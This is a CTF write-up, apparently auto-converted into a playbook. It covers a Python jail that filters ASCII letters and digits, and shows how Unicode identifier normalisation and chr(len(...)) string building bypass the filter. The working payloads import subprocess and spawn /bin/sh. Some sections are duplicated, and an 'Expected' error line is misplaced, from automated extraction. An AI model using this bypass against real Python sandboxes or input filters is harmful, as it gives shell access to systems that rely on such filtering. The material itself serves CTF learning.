# 3z ban jail - WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B3A5E6B4BF7CAD06`
> Repository: jcshan709/MoeCTF2026-WriteUp
> Original path: sandbox/3z_ban_jail.md
> Source: https://github.com/jcshan709/MoeCTF2026-WriteUp/blob/81536b80a9a2cb44430ea635959441b3c392bc40/sandbox/3z_ban_jail.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Python3 对 Unicode 字符进行了支持，可以使用 Unicode 字符作为标识符 例如，以下代码可以成功运行

## Concept

Python3 对 Unicode 字符进行了支持，可以使用 Unicode 字符作为标识符 例如，以下代码可以成功运行

## Objective

Reproduce the documented solution for 3z ban jail - WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 背景知识 - Python3的Unicode支持
- 背景知识 - Python3的Unicode支持 (command 2)
- Stage 1
- Stage 1 (command 2)

## Tools

python

## Phases

### analysis: 背景知识 - Python3的Unicode支持

Python3 对 Unicode 字符进行了支持，可以使用 Unicode 字符作为标识符 例如，以下代码可以成功运行

```python
def 打印(x):
    print(x)

你好世界 = 'Hello, World! 你好！'
打印(你好世界) # 输出 Hello, World! 你好！
```

### analysis: 背景知识 - Python3的Unicode支持 (command 2)

Python3 对 Unicode 字符进行了支持，可以使用 Unicode 字符作为标识符 例如，以下代码可以成功运行

```python
print(print == ᵖʳᵢⁿᵗ) # 输出 True
```

### analysis: Stage 1

源码用正则表达式简单地筛掉了ASCII字符中的大小写字母和数字 通过背景知识容易想到可以利用Unicode绕过检测 我们的目标Payload如下： :large_blue_circle: unicode_alter.py - 替换 Unicode 字符的脚本 这里的字符串显然不会转换，那有没有什么方式不用引号来表示字符串呢？ 有的兄弟，有的！这时候就要请出我们的chr大神了 先将subprocess和/bin/sh的每个字符变成ASCII值，再使用chr转化，最后拼接 :large_blue_circle: chr.py - 将字符串转化为chr拼接的脚本

```python
__import__('subprocess').call('/bin/sh')
```

**Expected:** Error: No module named 'ſᵘᵇᵖʳºᶜᵉſſ'

### analysis: Stage 1 (command 2)

源码用正则表达式简单地筛掉了ASCII字符中的大小写字母和数字 通过背景知识容易想到可以利用Unicode绕过检测 我们的目标Payload如下： :large_blue_circle: unicode_alter.py - 替换 Unicode 字符的脚本 这里的字符串显然不会转换，那有没有什么方式不用引号来表示字符串呢？ 有的兄弟，有的！这时候就要请出我们的chr大神了 先将subprocess和/bin/sh的每个字符变成ASCII值，再使用chr转化，最后拼接 :large_blue_circle: chr.py - 将字符串转化为chr拼接的脚本

```python
__ᵢᵐᵖºʳᵗ__('ſᵘᵇᵖʳºᶜᵉſſ').ᶜªˡˡ('/ᵇᵢⁿ/ſʰ')
```

**Expected:** Error: No module named 'ſᵘᵇᵖʳºᶜᵉſſ'

### analysis: 构建 Payload

最终的Payload如下

```python
__ᵢᵐᵖºʳᵗ__(ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))).ᶜªˡˡ(ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª"))+ᶜʰʳ(ˡᵉⁿ("ªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªªª")))
```

### analysis: 构建 Payload (command 2)

最终的Payload如下

```bash
cat /tmp/flag
<REDACTED_FLAG>
```

## Source

- Repository: `jcshan709/MoeCTF2026-WriteUp`
- Path: `sandbox/3z_ban_jail.md`
- Commit: `81536b80a9a2cb44430ea635959441b3c392bc40`
- URL: https://github.com/jcshan709/MoeCTF2026-WriteUp/blob/81536b80a9a2cb44430ea635959441b3c392bc40/sandbox/3z_ban_jail.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
